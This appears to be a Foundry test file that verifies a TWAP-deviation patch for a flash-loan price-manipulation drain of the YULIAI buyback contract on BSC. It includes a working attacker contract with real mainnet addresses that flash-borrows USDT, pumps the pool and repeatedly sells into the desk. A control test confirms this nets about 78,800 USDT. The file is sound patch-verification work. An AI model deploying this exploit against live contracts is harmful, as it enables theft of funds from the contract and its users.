// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the YULIAI buyback drain (BSC, Aug 2025).
//
// The buyback desk 0x8262…6282 (YULIAISWAPV2) pays sellers 95% of a PancakeSwap QuoterV2
// quote, i.e. of the pool's spot price, which the attacker pumps with a flash-loaned
// 200,000 USDT buy in the same transaction. The fix (patch/fix.diff): sellToken() and
// buyToken() first call _requireSpotNearTwap(), which reverts unless the pool's spot
// tick is within 200 ticks (~2%) of its 30-minute TWAP tick (pool.observe()).
//
// The desk is unverified on BscScan but verified on Sourcify (patch/verified/).
// patch/build-runtime.py proves that source compiles to the on-chain runtime and
// compiles patch/src/contracts/YULIAI_SWAP_V2.sol into the runtime etched here.
//
// Run: python3 patch/build-runtime.py && _shared/run_poc.sh 2025-08-YuliAI_exp -vv

address constant YULIAI = 0xDF54ee636a308E8Eb89a69B6893efa3183C2c1B5;
address constant MOOLAH = 0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C;
address constant USDT_ADDR = 0x55d398326f99059fF775485246999027B3197955;
address constant PANCAKE_ROUTER = 0x1b81D678ffb9C0263b24A97847620C99d213eB14;
address constant VICTIM = 0x8262325Bf1d8c3bE83EB99f5a74b8458Ebb96282;
address constant POOL = 0xa687C7B3c2Cf6AdAEF0c4eDAB234c55b88e01333;
address constant FEE_RECEIVER = 0x078F3F917c7355027a8388b7083B2199910c8A9a;

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IRouterV3P {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

interface IMoolahP {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IBuyback {
    function sellToken(uint256 amount) external payable;
    function buyToken(uint256 amount) external payable;
    function getPairPrice(address tokenIn, address tokenOut, uint256 amountIn, uint24 fee) external returns (uint256);
    function ticketExchangeNFTPrice() external view returns (uint256);
    function depositMinimum() external view returns (uint256);
    function isLimitInteger() external view returns (bool);
    function feeRate() external view returns (uint24);
    function ERC20Token() external view returns (address);
}

interface IPoolOracleP {
    function observe(uint32[] calldata secondsAgos) external view returns (int56[] memory, uint160[] memory);
}

interface IPoolP {
    function slot0() external view returns (uint160, int24, uint16, uint16, uint16, uint32, bool);
    function increaseObservationCardinalityNext(uint16 observationCardinalityNext) external;
}

/// The attack from test/2025-08-YuliAI.sol (AttackContract), copied unchanged apart from
/// the interface names so it can run against both versions.
contract YuliAIPatchAttacker {
    address public owner;

    constructor() {
        owner = msg.sender;
    }

    receive() external payable {}

    function swap(address tokenIn, address tokenOut, uint256 amountIn) public {
        bytes memory data = abi.encode(tokenIn, tokenOut, amountIn);
        IMoolahP(MOOLAH).flashLoan(USDT_ADDR, amountIn, data);
        IERC20P usdt = IERC20P(USDT_ADDR);
        usdt.transfer(owner, usdt.balanceOf(address(this)));
    }

    function onMoolahFlashLoan(uint256 assets, bytes calldata userData) public {
        (address yuliai_addr, address victim_addr,) = abi.decode(userData, (address, address, uint256));
        IERC20P usdt = IERC20P(USDT_ADDR);
        IERC20P yuliai = IERC20P(yuliai_addr);
        IRouterV3P router = IRouterV3P(PANCAKE_ROUTER);

        usdt.approve(PANCAKE_ROUTER, type(uint256).max);
        IRouterV3P.ExactInputSingleParams memory params = IRouterV3P.ExactInputSingleParams({
            tokenIn: USDT_ADDR,
            tokenOut: yuliai_addr,
            fee: 10_000,
            recipient: address(this),
            deadline: block.timestamp,
            amountIn: assets,
            amountOutMinimum: 0,
            sqrtPriceLimitX96: 0
        });
        router.exactInputSingle(params);

        yuliai.approve(victim_addr, type(uint256).max);
        IBuyback victim = IBuyback(victim_addr);
        uint256 tokenAmount = 95_638_810_142_121_233_859_331;
        for (uint256 i = 0; i < 40; i++) {
            try victim.sellToken{value: 0.00025 ether}(tokenAmount) {}
            catch {
                break;
            }
        }

        yuliai.approve(PANCAKE_ROUTER, type(uint256).max);
        params = IRouterV3P.ExactInputSingleParams({
            tokenIn: yuliai_addr,
            tokenOut: USDT_ADDR,
            fee: 10_000,
            recipient: address(this),
            deadline: block.timestamp,
            amountIn: yuliai.balanceOf(address(this)),
            amountOutMinimum: 0,
            sqrtPriceLimitX96: 0
        });
        router.exactInputSingle(params);

        usdt.approve(MOOLAH, assets);
    }
}

contract YuliAIPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x8262325bf1d8c3be83eb99f5a74b8458ebb96282.hex";
    uint256 constant SELL_AMOUNT = 95_638_810_142_121_233_859_331; // the attack's per-call YULIAI
    uint256 constant FLASH = 200_000 ether;

    IERC20P constant USDT = IERC20P(USDT_ADDR);
    IERC20P constant YULI = IERC20P(YULIAI);
    IBuyback constant DESK = IBuyback(VICTIM);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 57_432_056 - 1);
        vm.label(VICTIM, "YULIAI buyback desk");
        vm.label(POOL, "YULIAI/USDT V3 pool");
        vm.label(USDT_ADDR, "USDT");
        vm.label(YULIAI, "YULIAI");
    }

    function _applyPatch() internal {
        vm.etch(VICTIM, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (YuliAIPatchAttacker attacker) {
        attacker = _deployAttacker();
        attacker.swap(YULIAI, VICTIM, FLASH);
    }

    /// CREATE2: the fork state already has code at this contract's first CREATE address
    /// (the recorded run's AttackContract), so a plain `new` hits CreateCollision.
    function _deployAttacker() internal returns (YuliAIPatchAttacker attacker) {
        attacker = new YuliAIPatchAttacker{salt: bytes32(uint256(0x7a11))}();
        vm.deal(address(attacker), 0.01 ether);
    }

    /// Buys YULIAI with 200,000 USDT on the pool, as the attack's first step does.
    function _pump() internal returns (uint256 bought) {
        deal(USDT_ADDR, address(this), FLASH);
        USDT.approve(PANCAKE_ROUTER, type(uint256).max);
        bought = IRouterV3P(PANCAKE_ROUTER).exactInputSingle(
            IRouterV3P.ExactInputSingleParams({
                tokenIn: USDT_ADDR,
                tokenOut: YULIAI,
                fee: 10_000,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: FLASH,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
    }

    /// Control: on the original desk the attack drains the USDT float.
    function test_vulnerable_spotPriceDrainsBuyback() public {
        uint256 deskBefore = USDT.balanceOf(VICTIM);
        uint256 mineBefore = USDT.balanceOf(address(this));

        _attack();

        uint256 profit = USDT.balanceOf(address(this)) - mineBefore;
        emit log_named_decimal_uint("vulnerable: desk USDT before", deskBefore, 18);
        emit log_named_decimal_uint("vulnerable: desk USDT after", USDT.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit USDT", profit, 18);
        assertEq(profit, 78_799_932_076_881_681_340_252, "attacker nets ~78,799.93 USDT");
        assertLt(USDT.balanceOf(VICTIM), 2_852 ether, "float drained below one more payout");
    }

    /// Patched, same state: the same attack reverts as a whole and the desk keeps its float.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 deskUsdt = USDT.balanceOf(VICTIM);
        uint256 deskYuli = YULI.balanceOf(VICTIM);
        uint256 feeRecv = USDT.balanceOf(FEE_RECEIVER);
        uint256 mineBefore = USDT.balanceOf(address(this));

        YuliAIPatchAttacker attacker = _deployAttacker();
        // Every sellToken() reverts, the attacker's try/catch breaks out, it dumps all its
        // YULIAI back at a loss and cannot repay the 200,000 USDT flash loan.
        vm.expectRevert();
        attacker.swap(YULIAI, VICTIM, FLASH);

        emit log_named_decimal_uint("patched: desk USDT", USDT.balanceOf(VICTIM), 18);
        assertEq(USDT.balanceOf(VICTIM), deskUsdt, "desk keeps its USDT float");
        assertEq(YULI.balanceOf(VICTIM), deskYuli, "desk YULIAI unchanged");
        assertEq(USDT.balanceOf(FEE_RECEIVER), feeRecv, "no fee paid");
        assertEq(USDT.balanceOf(address(this)), mineBefore, "attacker gets nothing");

        // Where it bites in this state: after the pump, the pool's only observation slot
        // (cardinality 1) holds this block's swap, so there is no 30-minute history to
        // check the pumped price against and observe() fails closed with "OLD".
        uint256 bought = _pump();
        YULI.approve(VICTIM, type(uint256).max);
        vm.deal(address(this), 1 ether);
        vm.expectRevert(bytes("OLD"));
        DESK.sellToken{value: 0.00025 ether}(SELL_AMOUNT);
        assertEq(YULI.balanceOf(address(this)), bought);
        assertEq(USDT.balanceOf(VICTIM), deskUsdt);
    }

    /// Patched, with the pool's observation buffer grown (a permissionless call that
    /// any deployer of a TWAP check makes): the pumped price is rejected by the
    /// deviation check itself, in the same block.
    function test_patched_twapGuardRejectsPumpedPrice() public {
        _applyPatch();
        IPoolP(POOL).increaseObservationCardinalityNext(64);
        uint256 deskUsdt = USDT.balanceOf(VICTIM);

        // the full attack still reverts as a whole
        YuliAIPatchAttacker attacker = _deployAttacker();
        vm.expectRevert();
        attacker.swap(YULIAI, VICTIM, FLASH);
        assertEq(USDT.balanceOf(VICTIM), deskUsdt);

        // its first sellToken() after the pump, made directly: the deviation check reverts
        (, int24 tickBefore,,,,,) = IPoolP(POOL).slot0();
        _pump();
        (, int24 tickAfter,,,,,) = IPoolP(POOL).slot0();
        emit log_named_int("pool tick before pump", tickBefore);
        emit log_named_int("pool tick after pump", tickAfter);

        YULI.approve(VICTIM, type(uint256).max);
        vm.deal(address(this), 1 ether);
        vm.expectRevert(bytes("Spot price deviates from TWAP"));
        DESK.sellToken{value: 0.00025 ether}(SELL_AMOUNT);
        assertEq(USDT.balanceOf(VICTIM), deskUsdt, "desk keeps its USDT float");
    }

    /// Patched, pool as deployed (cardinality 1): the last swap was ~2h12m before the fork
    /// block, so observe() works (it extrapolates the current tick, so "TWAP" == spot here)
    /// and an honest seller still sells at the market price.
    function test_patched_honestSellAtSpotPrice() public {
        _applyPatch();
        address seller = makeAddr("seller");
        deal(YULIAI, seller, SELL_AMOUNT);
        vm.deal(seller, 1 ether);
        uint256 quote = DESK.getPairPrice(YULIAI, USDT_ADDR, SELL_AMOUNT, DESK.feeRate());
        uint256 deskBefore = USDT.balanceOf(VICTIM);

        vm.startPrank(seller);
        YULI.approve(VICTIM, SELL_AMOUNT);
        DESK.sellToken{value: DESK.ticketExchangeNFTPrice()}(SELL_AMOUNT);
        vm.stopPrank();

        uint256 got = USDT.balanceOf(seller);
        emit log_named_decimal_uint("patched: honest seller USDT", got, 18);
        assertEq(got, quote - (quote * 5) / 100, "seller gets 95% of the unmanipulated quote");
        assertEq(deskBefore - USDT.balanceOf(VICTIM), quote, "desk pays the quote (95% + 5% fee)");
        assertLt(got, 400 ether, "vs 2,709.89 USDT per call at the pumped price");
    }

    /// An ordinary 100 USDT buy on the pool, i.e. some other trader's swap.
    function _smallSwap() internal {
        deal(USDT_ADDR, address(this), 100 ether);
        USDT.approve(PANCAKE_ROUTER, type(uint256).max);
        IRouterV3P(PANCAKE_ROUTER).exactInputSingle(
            IRouterV3P.ExactInputSingleParams({
                tokenIn: USDT_ADDR,
                tokenOut: YULIAI,
                fee: 10_000,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: 100 ether,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
    }

    /// Advances time by `secs` (and blocks by roughly the same count).
    function _wait(uint256 secs) internal {
        vm.warp(block.timestamp + secs);
        vm.roll(block.number + secs);
    }

    /// Sells SELL_AMOUNT as a fresh honest seller; returns (USDT received, desk quote).
    function _honestSell(string memory name) internal returns (uint256 got, uint256 quote) {
        address seller = makeAddr(name);
        deal(YULIAI, seller, SELL_AMOUNT);
        vm.deal(seller, 1 ether);
        quote = DESK.getPairPrice(YULIAI, USDT_ADDR, SELL_AMOUNT, DESK.feeRate());
        vm.startPrank(seller);
        YULI.approve(VICTIM, SELL_AMOUNT);
        DESK.sellToken{value: DESK.ticketExchangeNFTPrice()}(SELL_AMOUNT);
        vm.stopPrank();
        got = USDT.balanceOf(seller);
    }

    /// Patched, pool as deployed (observation cardinality 1): the only observation is
    /// overwritten by every swap, so for 30 minutes after ANY swap in the pool observe()
    /// has no 30-minute history and every sellToken()/buyToken() reverts "OLD". This is the
    /// liveness cost of the fix without growing the pool's observation buffer.
    function test_patched_cardinality1BlocksTradesForThirtyMinutesAfterAnySwap() public {
        _applyPatch();
        _smallSwap();
        _wait(5 minutes);

        address seller = makeAddr("early seller");
        deal(YULIAI, seller, SELL_AMOUNT);
        vm.deal(seller, 1 ether);
        vm.startPrank(seller);
        YULI.approve(VICTIM, SELL_AMOUNT);
        vm.expectRevert(bytes("OLD"));
        DESK.sellToken{value: 0.00025 ether}(SELL_AMOUNT);
        vm.stopPrank();

        _wait(26 minutes); // 31 minutes after the swap
        (uint256 got, uint256 quote) = _honestSell("late seller");
        emit log_named_decimal_uint("cardinality 1: seller USDT 31 min after a swap", got, 18);
        assertEq(got, quote - (quote * 5) / 100, "trades work again once the swap is 30 minutes old");
    }

    /// Patched, with the pool's observation buffer grown: 5 minutes after an ordinary
    /// swap, observe() interpolates a real 30-minute TWAP, the small swap keeps the spot
    /// tick within 200 ticks of it, and an honest seller gets 95% of the quote.
    function test_patched_grownBufferHonestSellAfterOrdinarySwap() public {
        _applyPatch();
        IPoolP(POOL).increaseObservationCardinalityNext(64);
        _smallSwap(); // writes a second observation (cardinality grows to 64)
        _wait(5 minutes);

        (, int24 spotTick,,,,,) = IPoolP(POOL).slot0();
        uint32[] memory secondsAgos = new uint32[](2);
        secondsAgos[0] = 30 minutes;
        (int56[] memory cum,) = IPoolOracleP(POOL).observe(secondsAgos);
        int56 twapTick = (cum[1] - cum[0]) / int56(30 minutes);
        emit log_named_int("grown buffer: spot tick", spotTick);
        emit log_named_int("grown buffer: 30-min TWAP tick", twapTick);
        assertTrue(int56(spotTick) != twapTick, "a real average, not the extrapolated spot tick");

        (uint256 got, uint256 quote) = _honestSell("seller after swap");
        emit log_named_decimal_uint("grown buffer: honest seller USDT", got, 18);
        assertEq(got, quote - (quote * 5) / 100, "seller gets 95% of the quote");
    }

    /// Patched: buyToken() (also guarded) still works for an honest buyer.
    function test_patched_honestBuyStillWorks() public {
        _applyPatch();
        address buyer = makeAddr("buyer");
        uint256 amount = 100 ether;
        emit log_named_uint("depositMinimum", DESK.depositMinimum());
        if (DESK.isLimitInteger()) assertEq(amount % DESK.depositMinimum(), 0);
        deal(USDT_ADDR, buyer, amount);
        vm.deal(buyer, 1 ether);
        uint256 quote = DESK.getPairPrice(USDT_ADDR, YULIAI, amount, DESK.feeRate());

        vm.startPrank(buyer);
        USDT.approve(VICTIM, amount);
        DESK.buyToken{value: DESK.ticketExchangeNFTPrice()}(amount);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: honest buyer YULIAI", YULI.balanceOf(buyer), 18);
        assertEq(YULI.balanceOf(buyer), quote, "buyer gets the quoted YULIAI");
        assertEq(USDT.balanceOf(buyer), 0);
    }
}
